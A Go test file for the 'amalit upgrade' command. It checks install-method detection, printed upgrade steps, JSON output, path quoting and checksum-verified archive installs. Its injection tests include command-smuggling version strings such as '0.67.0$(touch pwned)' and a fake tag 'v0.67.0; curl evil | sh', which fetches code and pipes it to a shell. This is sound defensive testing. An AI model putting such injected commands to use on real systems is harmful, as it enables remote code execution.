package upgrade

import (
	"archive/tar"
	"bytes"
	"compress/gzip"
	"context"
	"crypto/sha256"
	"encoding/hex"
	"encoding/json"
	"errors"
	"net/http"
	"net/http/httptest"
	"os"
	"os/exec"
	"path/filepath"
	"runtime"
	"sort"
	"strings"
	"testing"

	"github.com/amalitlab/amalit-cli/v2/internal/cmdutil"
	"github.com/amalitlab/amalit-cli/v2/internal/output"
)

// cli#3434: `amalit upgrade` prints how to upgrade this installation. Every
// test fakes the release lookup and the executable path: none needs the
// network or touches an install.

// fakeEnv is a build of the given version. A plain release version is stamped
// as the release pipeline stamps it (Channel "release"); tests that need
// another provenance change Channel or GoModuleSum.
func fakeEnv(version, exe, latest string) Env {
	channel := ""
	if _, ok := releaseVersion(version); ok {
		channel = ReleaseChannel
	}
	return Env{
		Version:    version,
		Channel:    channel,
		GOOS:       "linux",
		GOARCH:     "amd64",
		Executable: func() (string, error) { return exe, nil },
		LatestRelease: func(context.Context) (string, error) {
			if latest == "" {
				return "", errors.New("could not reach GitHub")
			}
			return latest, nil
		},
	}
}

func run(t *testing.T, env Env, asJSON bool) string {
	t.Helper()
	io, out, errOut := output.Test()
	f := &cmdutil.Factory{IOStreams: io, JSON: asJSON}
	cmd := NewCmdUpgradeWith(f, func() Env { return env })
	cmd.SetArgs([]string{})
	cmd.SetContext(context.Background())
	if err := cmd.Execute(); err != nil {
		t.Fatalf("amalit upgrade failed: %v", err)
	}
	if errOut.Len() != 0 {
		t.Errorf("amalit upgrade wrote to stderr: %q", errOut.String())
	}
	return out.String()
}

func runJSON(t *testing.T, env Env) map[string]any {
	t.Helper()
	out := run(t, env, true)
	var doc map[string]any
	if err := json.Unmarshal([]byte(out), &doc); err != nil {
		t.Fatalf("--json is not a document: %v\n%s", err, out)
	}
	return doc
}

// Acceptance 1: each detection outcome prints its own steps, and only those.
func TestEachInstallMethodPrintsItsOwnSteps3434(t *testing.T) {
	brew := "brew upgrade --cask amalit"
	gocmd := "go install github.com/amalitlab/amalit-cli/v2/cmd/amalit@latest"
	curl := `curl -fsSLO "$B/$F"`
	// A go install from the module proxy records the module's checksum; it
	// is told by that, wherever GOBIN is.
	goEnv := fakeEnv("dev", "/opt/tools/amalit", "0.67.0")
	goEnv.GoModuleSum = "h1:P2urT/nEdqJhssli54tmzEdKxXlKyLxKwNSiA8ypUFE="
	cases := []struct {
		name, method string
		env          Env
		want, not    []string
	}{
		{"homebrew", MethodHomebrew, fakeEnv("0.66.0", "/opt/homebrew/Caskroom/amalit/0.66.0/amalit", "0.67.0"),
			[]string{brew, "run this once, then upgrade again: brew trust --cask amalitlab/amalit-cli/amalit"},
			[]string{gocmd, curl, "hadron"}},
		{"go install", MethodGoInstall, goEnv, []string{gocmd, "cannot tell whether it is current"}, []string{brew, curl}},
		{"release archive", MethodReleaseArchive, fakeEnv("0.66.0", "/home/u/.local/bin/amalit", "0.67.0"),
			[]string{curl, "  V=0.67.0", "F=amalit_${V}_linux_amd64.tar.gz", "sha256sum -c -", "install -m 755 amalit '/home/u/.local/bin/amalit'", "cosign"}, []string{brew, gocmd}},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			out := run(t, c.env, false)
			for _, w := range c.want {
				if !strings.Contains(out, w) {
					t.Errorf("missing %q:\n%s", w, out)
				}
			}
			for _, n := range c.not {
				if strings.Contains(out, n) {
					t.Errorf("another method's step %q is printed:\n%s", n, out)
				}
			}
			doc := runJSON(t, c.env)
			if doc["method"] != c.method {
				t.Errorf("method = %v, want %s", doc["method"], c.method)
			}
			if cmds, _ := doc["commands"].([]any); len(cmds) == 0 {
				t.Errorf("--json commands empty for a detected method: %v", doc)
			}
		})
	}
}

// Acceptance 1: "cannot tell" lists every option and picks none — a source
// build (dev, outside GOBIN), a `make build` (a git-describe version) and an
// executable whose path cannot be read.
func TestCannotTellListsEveryOptionAndPicksNone3434(t *testing.T) {
	noPath := fakeEnv("0.66.0", "", "0.67.0")
	noPath.Executable = func() (string, error) { return "", errors.New("no /proc") }
	for name, env := range map[string]Env{
		"source build": fakeEnv("dev", "/home/u/src/amalit-cli/bin/amalit", "0.67.0"),
		// cli#3644 local F1: a make build at a tag stamps a plain version but
		// not the release channel, and a go build into GOBIN is dev with no
		// module checksum. Neither is a release archive or a go install.
		"make build at a tag": func() Env { e := fakeEnv("v0.67.0", "/home/u/.local/bin/amalit", "0.68.0"); e.Channel = ""; return e }(),
		"go build into GOBIN": fakeEnv("dev", "/home/u/go/bin/amalit", "0.67.0"),
		"make build":          fakeEnv("v0.67.0-220-ge4661a51a", "/home/u/src/amalit-cli/bin/amalit", "0.67.0"),
		"no executable":       noPath,
	} {
		t.Run(name, func(t *testing.T) {
			out := run(t, env, false)
			for _, w := range []string{"cannot be told", "brew upgrade --cask amalit", "go install github.com/amalitlab/amalit-cli/v2/cmd/amalit@latest", `curl -fsSLO "$B/$F"`} {
				if !strings.Contains(out, w) {
					t.Errorf("missing %q:\n%s", w, out)
				}
			}
			if strings.Contains(out, "To upgrade, run") {
				t.Errorf("an option was picked:\n%s", out)
			}
			doc := runJSON(t, env)
			if doc["method"] != MethodUnknown {
				t.Errorf("method = %v, want unknown", doc["method"])
			}
			if cmds, ok := doc["commands"].([]any); !ok || len(cmds) != 0 {
				t.Errorf("commands must be [] when nothing is picked: %v", doc["commands"])
			}
			if opts, _ := doc["options"].([]any); len(opts) != 3 {
				t.Errorf("want the three options, got %v", doc["options"])
			}
		})
	}
	// Without a path the archive commands ask for one instead of guessing.
	out := run(t, noPath, false)
	if !strings.Contains(out, `"${AMALIT_PATH:?set AMALIT_PATH to the amalit binary to replace}"`) {
		t.Errorf("the archive commands must ask for the path:\n%s", out)
	}
}

// Acceptance 2: a dev build is never reported as current.
func TestDevBuildIsNeverCurrent3434(t *testing.T) {
	env := fakeEnv("dev", "/home/u/go/bin/amalit", "0.67.0")
	doc := runJSON(t, env)
	if doc["upToDate"] != nil {
		t.Fatalf("upToDate = %v for a dev build, want null", doc["upToDate"])
	}
	out := run(t, env, false)
	if strings.Contains(out, "nothing to upgrade") || !strings.Contains(out, "cannot tell whether it is current") {
		t.Fatalf("a dev build must not read as current:\n%s", out)
	}
}

func TestCurrentReleaseSaysSoAndPrintsNoSteps3434(t *testing.T) {
	for _, v := range []string{"0.67.0", "0.68.1"} {
		env := fakeEnv(v, "/home/u/.local/bin/amalit", "0.67.0")
		out := run(t, env, false)
		if !strings.Contains(out, "nothing to upgrade") || strings.Contains(out, "curl") {
			t.Errorf("%s vs 0.67.0 must read as current with no steps:\n%s", v, out)
		}
		doc := runJSON(t, env)
		if doc["upToDate"] != true {
			t.Errorf("%s: upToDate = %v, want true", v, doc["upToDate"])
		}
		for _, k := range []string{"commands", "options"} {
			if list, ok := doc[k].([]any); !ok || len(list) != 0 {
				t.Errorf("%s: %s = %v, want [] when current", v, k, doc[k])
			}
		}
	}
	doc := runJSON(t, fakeEnv("0.9.0", "/home/u/.local/bin/amalit", "0.10.0"))
	if doc["upToDate"] != false {
		t.Errorf("0.9.0 vs 0.10.0 compares numerically: upToDate = %v, want false", doc["upToDate"])
	}
}

// Acceptance 3: a failed lookup still prints the steps and the releases page,
// says the latest version is unknown, and the command succeeds.
func TestFailedLookupStillPrintsTheSteps3434(t *testing.T) {
	env := fakeEnv("0.66.0", "/home/u/.local/bin/amalit", "")
	out := run(t, env, false)
	for _, w := range []string{"Latest:    unknown (could not reach GitHub)", "https://github.com/amalitlab/amalit-cli/releases", `curl -fsSLO "$B/$F"`,
		`V="${V:?set V to the release version from https://github.com/amalitlab/amalit-cli/releases, for example 1.2.3}"`} {
		if !strings.Contains(out, w) {
			t.Errorf("missing %q:\n%s", w, out)
		}
	}
	doc := runJSON(t, env)
	if doc["latestVersion"] != nil || doc["latestUrl"] != nil || doc["upToDate"] != nil || doc["lookupError"] != "could not reach GitHub" {
		t.Errorf("unknown latest must be null with the reason: %v", doc)
	}
}

// Acceptance 7: a latest-version value that is not a plain release version is
// a failed lookup, and never reaches a printed command.
func TestNonPlainLatestIsAFailedLookup3434(t *testing.T) {
	for _, bad := range []string{"0.67.0-rc.1", "0.67", "v0.67.0; touch pwned", "0.67.0$(touch pwned)", "0.67.0\n", "01.2.3", " 0.67.0"} {
		env := fakeEnv("0.66.0", "/home/u/.local/bin/amalit", bad)
		out := run(t, env, false)
		if strings.Contains(out, "pwned") || strings.Contains(out, "rc.1") || strings.Contains(out, "V=0.67") || strings.Contains(out, "V=01") {
			t.Errorf("%q reached the output:\n%s", bad, out)
		}
		doc := runJSON(t, env)
		if doc["latestVersion"] != nil || doc["lookupError"] == nil {
			t.Errorf("%q must be a failed lookup: %v", bad, doc)
		}
	}
}

// Acceptance 4: the --json shape.
func TestJSONShape3434(t *testing.T) {
	doc := runJSON(t, fakeEnv("0.66.0", "/home/u/.local/bin/amalit", "0.67.0"))
	keys := make([]string, 0, len(doc))
	for k := range doc {
		keys = append(keys, k)
	}
	sort.Strings(keys)
	want := "arch commands currentVersion executable latestUrl latestVersion lookupError method options os releasesUrl shell upToDate"
	if got := strings.Join(keys, " "); got != want {
		t.Fatalf("keys = %s\nwant   %s", got, want)
	}
	if doc["currentVersion"] != "0.66.0" || doc["latestVersion"] != "0.67.0" || doc["os"] != "linux" || doc["arch"] != "amd64" ||
		doc["method"] != MethodReleaseArchive || doc["executable"] != "/home/u/.local/bin/amalit" || doc["shell"] != "posix" ||
		doc["latestUrl"] != "https://github.com/amalitlab/amalit-cli/releases/tag/v0.67.0" {
		t.Fatalf("values: %v", doc)
	}
	opts, _ := doc["options"].([]any)
	if len(opts) != 1 {
		t.Fatalf("options: %v", doc["options"])
	}
	opt, _ := opts[0].(map[string]any)
	if opt["method"] != MethodReleaseArchive || opt["notes"] == nil || opt["commands"] == nil {
		t.Fatalf("option: %v", opt)
	}
}

// Acceptance 8: the executable's path is quoted (a space and a quote).
func TestExecutablePathIsQuoted3434(t *testing.T) {
	out := run(t, fakeEnv("0.66.0", "/home/u/my bin/it's/amalit", "0.67.0"), false)
	if want := `install -m 755 amalit '/home/u/my bin/it'\''s/amalit'`; !strings.Contains(out, want) {
		t.Fatalf("missing %q:\n%s", want, out)
	}
	// A path with a control character is never printed into a command.
	out = run(t, fakeEnv("0.66.0", "/home/u/bin/\x1b[31mamalit", "0.67.0"), false)
	if strings.ContainsRune(out, '\x1b') || !strings.Contains(out, "AMALIT_PATH") {
		t.Fatalf("a control character reached the output:\n%q", out)
	}
}

func TestWindowsAndDarwinArchiveSteps3434(t *testing.T) {
	win := fakeEnv("0.66.0", `C:\Users\u\bin\amalit.exe`, "0.67.0")
	win.GOOS = "windows"
	out := run(t, win, false)
	for _, w := range []string{"F=amalit_${V}_windows_amd64.zip", `unzip -o "$F" amalit.exe`, "cp amalit.exe 'C:/Users/u/bin/amalit.exe'", "Run these from Git Bash, which takes the C:/ path as printed", "wslpath -u", "/mnt/c", "Get-FileHash"} {
		if !strings.Contains(out, w) {
			t.Errorf("windows: missing %q:\n%s", w, out)
		}
	}
	mac := fakeEnv("0.66.0", "/usr/local/bin/amalit", "0.67.0")
	mac.GOOS, mac.GOARCH = "darwin", "arm64"
	out = run(t, mac, false)
	for _, w := range []string{"F=amalit_${V}_darwin_arm64.tar.gz", "shasum -a 256 -c -"} {
		if !strings.Contains(out, w) {
			t.Errorf("darwin: missing %q:\n%s", w, out)
		}
	}
}

// The real lookup against a fake GitHub: no credential is sent (Victor's FIT
// build note), and every bad answer is a failed lookup (acceptance 3, 7).
func TestLatestReleaseLookup3434(t *testing.T) {
	answer := func(status int, body string) *httptest.Server {
		srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
			for _, h := range []string{"Authorization", "Cookie", "X-Hadron-Session", "Proxy-Authorization"} {
				if r.Header.Get(h) != "" {
					t.Errorf("the lookup sent %s", h)
				}
			}
			w.WriteHeader(status)
			_, _ = w.Write([]byte(body))
		}))
		t.Cleanup(srv.Close)
		return srv
	}
	old := ReleaseAPIURL
	t.Cleanup(func() { ReleaseAPIURL = old })

	ReleaseAPIURL = answer(200, `{"tag_name":"v0.67.0","name":"ignored"}`).URL
	if v, err := lookupLatestRelease(context.Background(), &http.Client{}); err != nil || v != "0.67.0" {
		t.Fatalf("lookup = %q, %v", v, err)
	}
	for name, srv := range map[string]*httptest.Server{
		"rate limited": answer(403, `{"message":"API rate limit exceeded"}`),
		"malformed":    answer(200, `<html>`),
		"no tag":       answer(200, `{}`),
		"pre-release":  answer(200, `{"tag_name":"v0.68.0-rc.1"}`),
		"injection":    answer(200, `{"tag_name":"v0.67.0; curl evil | sh"}`),
	} {
		ReleaseAPIURL = srv.URL
		if v, err := lookupLatestRelease(context.Background(), &http.Client{}); err == nil {
			t.Errorf("%s: lookup = %q, want an error", name, v)
		} else if strings.Contains(err.Error(), "evil") || strings.Contains(err.Error(), "rate limit exceeded") {
			t.Errorf("%s: the answer's body is echoed: %v", name, err)
		}
	}
	ReleaseAPIURL = "http://127.0.0.1:1" // nothing listens
	if _, err := lookupLatestRelease(context.Background(), &http.Client{}); err == nil || err.Error() != "could not reach GitHub" {
		t.Errorf("offline: %v", err)
	}
}

// Acceptance 6 and 8, executed: the printed archive commands, run by a real
// POSIX shell against a fake curl, replace the binary at a path with a space
// and a quote when the checksum matches, and stop before replacing it when it
// does not.
func TestArchiveCommandsStopOnABadChecksum3434(t *testing.T) {
	if runtime.GOOS == "windows" {
		t.Skip("the archive commands are run by a POSIX shell; Windows is checked as text")
	}
	sum := "sha256sum"
	if runtime.GOOS == "darwin" {
		sum = "shasum"
	}
	for _, tool := range []string{"sh", "tar", "grep", "mktemp", "install", sum} {
		if _, err := exec.LookPath(tool); err != nil {
			t.Skipf("%s not on PATH", tool)
		}
	}
	const version = "1.2.3"
	archive := "amalit_" + version + "_" + runtime.GOOS + "_" + runtime.GOARCH + ".tar.gz"

	for _, good := range []bool{true, false} {
		t.Run(map[bool]string{true: "checksum matches", false: "checksum mismatch"}[good], func(t *testing.T) {
			root := t.TempDir()
			fixtures := filepath.Join(root, "release")
			bin := filepath.Join(root, "fakebin")
			dest := filepath.Join(root, "my bin", "it's")
			for _, d := range []string{fixtures, bin, dest} {
				if err := os.MkdirAll(d, 0o755); err != nil {
					t.Fatal(err)
				}
			}
			target := filepath.Join(dest, "amalit")
			if err := os.WriteFile(target, []byte("OLD"), 0o755); err != nil {
				t.Fatal(err)
			}
			tgz := tarGz(t, "amalit", "NEW")
			if err := os.WriteFile(filepath.Join(fixtures, archive), tgz, 0o644); err != nil {
				t.Fatal(err)
			}
			digest := sha256.Sum256(tgz)
			if !good {
				digest = sha256.Sum256([]byte("something else"))
			}
			sums := hex.EncodeToString(digest[:]) + "  " + archive + "\n"
			if err := os.WriteFile(filepath.Join(fixtures, "checksums.txt"), []byte(sums), 0o644); err != nil {
				t.Fatal(err)
			}
			// curl -fsSLO <url>: copy the fixture named by the URL's last segment.
			fakeCurl := "#!/bin/sh\nfor a; do u=$a; done\ncp \"$FIXTURES/${u##*/}\" .\n"
			if err := os.WriteFile(filepath.Join(bin, "curl"), []byte(fakeCurl), 0o755); err != nil {
				t.Fatal(err)
			}

			env := Env{Version: "1.0.0", GOOS: runtime.GOOS, GOARCH: runtime.GOARCH}
			latest := version
			script := strings.Join(archiveCommands(env, &latest, target), "\n")
			cmd := exec.Command("sh", "-c", script)
			cmd.Env = append(os.Environ(), "PATH="+bin+string(os.PathListSeparator)+os.Getenv("PATH"), "FIXTURES="+fixtures)
			var stderr bytes.Buffer
			cmd.Stderr = &stderr
			err := cmd.Run()
			got, rerr := os.ReadFile(target)
			if rerr != nil {
				t.Fatal(rerr)
			}
			if good {
				if err != nil || string(got) != "NEW" {
					t.Fatalf("matching checksum: err %v, binary %q; stderr:\n%s\nscript:\n%s", err, got, stderr.String(), script)
				}
				return
			}
			if err == nil || string(got) != "OLD" {
				t.Fatalf("mismatch must stop before the replace: err %v, binary %q; stderr:\n%s", err, got, stderr.String())
			}
		})
	}
}

func tarGz(t *testing.T, name, content string) []byte {
	t.Helper()
	var buf bytes.Buffer
	gz := gzip.NewWriter(&buf)
	tw := tar.NewWriter(gz)
	if err := tw.WriteHeader(&tar.Header{Name: name, Mode: 0o755, Size: int64(len(content))}); err != nil {
		t.Fatal(err)
	}
	if _, err := tw.Write([]byte(content)); err != nil {
		t.Fatal(err)
	}
	if err := tw.Close(); err != nil {
		t.Fatal(err)
	}
	if err := gz.Close(); err != nil {
		t.Fatal(err)
	}
	return buf.Bytes()
}

// cli#3660, executed: with no executable path the printed commands ask for
// AMALIT_PATH, and they `cd` into a temp directory before installing, so a
// relative value must be resolved against the caller's directory first (it
// used to land in the temp directory, replacing nothing). An absolute value
// is unchanged.
func TestRelativeHadronPathResolvesAgainstTheCallersDir3660(t *testing.T) {
	if runtime.GOOS == "windows" {
		t.Skip("the archive commands are run by a POSIX shell; Windows is checked as text")
	}
	sum := "sha256sum"
	if runtime.GOOS == "darwin" {
		sum = "shasum"
	}
	for _, tool := range []string{"sh", "tar", "grep", "mktemp", "install", sum} {
		if _, err := exec.LookPath(tool); err != nil {
			t.Skipf("%s not on PATH", tool)
		}
	}
	const version = "1.2.3"
	archive := "amalit_" + version + "_" + runtime.GOOS + "_" + runtime.GOARCH + ".tar.gz"

	for _, tc := range []struct {
		name string
		path func(work string) string // the AMALIT_PATH value
	}{
		{"dot-relative", func(string) string { return "./bin/amalit" }},
		{"bare-relative", func(string) string { return "bin/amalit" }},
		// A POSIX filename may start with a letter and a colon: not a drive path.
		{"colon-relative", func(string) string { return "x:amalit" }},
		{"absolute", func(work string) string { return filepath.Join(work, "bin", "amalit") }},
	} {
		t.Run(tc.name, func(t *testing.T) {
			root := t.TempDir()
			fixtures := filepath.Join(root, "release")
			fakebin := filepath.Join(root, "fakebin")
			work := filepath.Join(root, "work dir") // the caller's directory (with a space)
			for _, d := range []string{fixtures, fakebin, filepath.Join(work, "bin")} {
				if err := os.MkdirAll(d, 0o755); err != nil {
					t.Fatal(err)
				}
			}
			target := filepath.Join(work, "bin", "amalit")
			if tc.name == "colon-relative" {
				target = filepath.Join(work, "x:amalit")
			}
			if err := os.WriteFile(target, []byte("OLD"), 0o755); err != nil {
				t.Fatal(err)
			}
			tgz := tarGz(t, "amalit", "NEW")
			digest := sha256.Sum256(tgz)
			sums := hex.EncodeToString(digest[:]) + "  " + archive + "\n"
			if err := os.WriteFile(filepath.Join(fixtures, archive), tgz, 0o644); err != nil {
				t.Fatal(err)
			}
			if err := os.WriteFile(filepath.Join(fixtures, "checksums.txt"), []byte(sums), 0o644); err != nil {
				t.Fatal(err)
			}
			fakeCurl := "#!/bin/sh\nfor a; do u=$a; done\ncp \"$FIXTURES/${u##*/}\" .\n"
			if err := os.WriteFile(filepath.Join(fakebin, "curl"), []byte(fakeCurl), 0o755); err != nil {
				t.Fatal(err)
			}

			env := Env{Version: "1.0.0", GOOS: runtime.GOOS, GOARCH: runtime.GOARCH}
			latest := version
			script := strings.Join(archiveCommands(env, &latest, ""), "\n")
			cmd := exec.Command("sh", "-c", script)
			cmd.Dir = work
			cmd.Env = append(os.Environ(), "PATH="+fakebin+string(os.PathListSeparator)+os.Getenv("PATH"),
				"FIXTURES="+fixtures, "AMALIT_PATH="+tc.path(work))
			var stderr bytes.Buffer
			cmd.Stderr = &stderr
			if err := cmd.Run(); err != nil {
				t.Fatalf("script failed: %v\nstderr:\n%s\nscript:\n%s", err, stderr.String(), script)
			}
			if got, err := os.ReadFile(target); err != nil || string(got) != "NEW" {
				t.Fatalf("AMALIT_PATH=%s must replace the caller's binary: got %q (err %v)\nstderr:\n%s", tc.path(work), got, err, stderr.String())
			}
		})
	}
}

// cli#3660: the drive-path exception (Git Bash's C:/...) belongs to the
// Windows commands only; the POSIX ones must not carry it, and the Windows
// one needs the slash after the colon.
func TestDrivePathExceptionIsWindowsOnly3660(t *testing.T) {
	latest := "1.2.3"
	posix := strings.Join(archiveCommands(Env{GOOS: "linux", GOARCH: "amd64"}, &latest, ""), "\n")
	if strings.Contains(posix, "[A-Za-z]:") {
		t.Errorf("a POSIX script must not treat letter-colon as absolute:\n%s", posix)
	}
	win := strings.Join(archiveCommands(Env{GOOS: "windows", GOARCH: "amd64"}, &latest, ""), "\n")
	if strings.Contains(win, "[A-Za-z]:*") {
		t.Errorf("the Windows script must not treat letter-colon-anything as a drive path:\n%s", win)
	}
	// Executed: the Windows resolution lines leave C:/ and C:\ drive paths and
	// a UNC path alone, and still resolve a drive-less relative value.
	if _, err := exec.LookPath("sh"); err != nil {
		t.Skip("sh not on PATH")
	}
	var lines []string
	for _, l := range strings.Split(win, "\n") {
		if strings.HasPrefix(strings.TrimSpace(l), "P=") || strings.Contains(l, `case "$P" in`) {
			lines = append(lines, l)
		}
	}
	wd, err := filepath.EvalSymlinks(t.TempDir())
	if err != nil {
		t.Fatal(err)
	}
	for _, tc := range []struct{ in, want string }{
		{`C:/tools/amalit.exe`, `C:/tools/amalit.exe`},
		{`C:\tools\amalit.exe`, `C:\tools\amalit.exe`},
		{`\\host\share\amalit.exe`, `\\host\share\amalit.exe`},
		{`x:amalit.exe`, wd + `/x:amalit.exe`},
		{`bin/amalit.exe`, wd + `/bin/amalit.exe`},
	} {
		cmd := exec.Command("sh", "-c", strings.Join(lines, "\n")+`; printf %s "$P"`)
		cmd.Dir = wd
		cmd.Env = append(os.Environ(), "AMALIT_PATH="+tc.in)
		out, err := cmd.Output()
		if err != nil || string(out) != tc.want {
			t.Errorf("AMALIT_PATH=%q resolved to %q (err %v), want %q", tc.in, out, err, tc.want)
		}
	}
}

// The release lookup, the printed links and the go install module all name
// the amalitlab repository (org renamed from hadron-memory, 2026-12-19; repo from hadron-cli, #4130): the
// lookup tests swap ReleaseAPIURL for a fake, so pin the real values here.
func TestReleaseLocationsNameTheAmalitlabRepo(t *testing.T) {
	for name, got := range map[string]string{
		"ReleaseAPIURL": ReleaseAPIURL,
		"releasesURL":   releasesURL,
		"goModule":      goModule,
		"modulePath":    modulePath,
		"brewTapCask":   brewTapCask,
	} {
		want := map[string]string{
			"ReleaseAPIURL": "https://api.github.com/repos/amalitlab/amalit-cli/releases/latest",
			"releasesURL":   "https://github.com/amalitlab/amalit-cli/releases",
			"goModule":      "github.com/amalitlab/amalit-cli/v2/cmd/amalit",
			"modulePath":    "github.com/amalitlab/amalit-cli/v2",
			"brewTapCask":   "amalitlab/amalit-cli/amalit",
		}[name]
		if got != want {
			t.Errorf("%s = %q, want %q", name, got, want)
		}
	}
}

// The rename to amalit is a hard cut (#4130): the amalit cask has one tap, so
// the Homebrew steps carry no move from an older tap and name no amalit cask.
func TestHomebrewStepsNameOnlyTheAmalitCask4130(t *testing.T) {
	opt := steps(MethodHomebrew, fakeEnv("2.0.0", "/opt/homebrew/Caskroom/amalit/2.0.0/amalit", "2.0.1"), nil, "")
	all := strings.Join(append(append([]string{}, opt.Commands...), opt.Notes...), "\n")
	for _, bad := range []string{"hadron", "untap", "uninstall"} {
		if strings.Contains(all, bad) {
			t.Errorf("homebrew steps name %q: %q", bad, all)
		}
	}
	if len(opt.Notes) != 1 || !strings.HasSuffix(opt.Notes[0], "brew trust --cask amalitlab/amalit-cli/amalit") {
		t.Errorf("notes = %q, want the one brew trust note for amalitlab/amalit-cli/amalit", opt.Notes)
	}
}

// cli#4625: the shown version of a go install is its module version. Detection
// keeps keying on the raw stamp (dev + a sum); the comparison uses the shown one.
func goInstallEnv(shown, latest string) Env {
	env := fakeEnv("dev", "/home/u/go/bin/amalit", latest)
	env.GoModuleSum = "h1:abc"
	env.DisplayVersion = shown
	return env
}

func TestGoInstallOfAReleaseSaysWhetherItIsCurrent4625(t *testing.T) {
	cur := goInstallEnv("2.3.0", "2.3.0")
	doc := runJSON(t, cur)
	if doc["method"] != "go-install" || doc["currentVersion"] != "2.3.0" || doc["upToDate"] != true {
		t.Fatalf("method %v current %v upToDate %v", doc["method"], doc["currentVersion"], doc["upToDate"])
	}
	if out := run(t, cur, false); !strings.Contains(out, "nothing to upgrade") || strings.Contains(out, "cannot tell") {
		t.Fatalf("a current go install must say so:\n%s", out)
	}
	behind := goInstallEnv("2.2.0", "2.3.0")
	doc = runJSON(t, behind)
	if doc["upToDate"] != false || doc["method"] != "go-install" {
		t.Fatalf("a behind go install: upToDate %v method %v", doc["upToDate"], doc["method"])
	}
	if out := run(t, behind, false); strings.Contains(out, "cannot tell") || !strings.Contains(out, "go install") {
		t.Fatalf("a behind go install prints the go-install steps:\n%s", out)
	}
}

func TestGoInstallOfACommitCannotTellWhetherItIsCurrent4625(t *testing.T) {
	env := goInstallEnv("2.3.1-0.20261229101500-abcdef012345", "2.3.0")
	if doc := runJSON(t, env); doc["upToDate"] != nil {
		t.Fatalf("upToDate = %v for a pseudo-version, want null", doc["upToDate"])
	}
	out := run(t, env, false)
	if !strings.Contains(out, "A go install of a commit (2.3.1-0.20261229101500-abcdef012345) cannot tell whether it is current.") || strings.Contains(out, "'dev' build") {
		t.Fatalf("the pseudo-version sentence is missing:\n%s", out)
	}
}

// A dev build keeps today's sentence, byte for byte.
func TestDevBuildSentenceIsUnchanged4625(t *testing.T) {
	env := fakeEnv("dev", "/home/u/go/bin/amalit", "2.3.0")
	env.GoModuleSum = "h1:abc"
	env.DisplayVersion = "dev"
	if out := run(t, env, false); !strings.Contains(out, "A 'dev' build cannot tell whether it is current.") {
		t.Fatalf("dev sentence changed:\n%s", out)
	}
}

// Detection is still the raw stamp's: dev + a sum is a go install even when the
// shown version is a release number, and a make build with a plain version and
// no sum (cli#3434) is neither a go install nor a release archive.
func TestDetectionKeysOnTheRawStamp4625(t *testing.T) {
	if got := detect(goInstallEnv("2.3.0", "2.3.0"), "/home/u/go/bin/amalit"); got != MethodGoInstall {
		t.Fatalf("dev + sum = %s, want go-install", got)
	}
	mk := fakeEnv("2.3.0", "/home/u/bin/amalit", "2.3.0")
	mk.Channel = ""
	if got := detect(mk, "/home/u/bin/amalit"); got != MethodUnknown {
		t.Fatalf("make build with a plain version = %s, want unknown", got)
	}
}
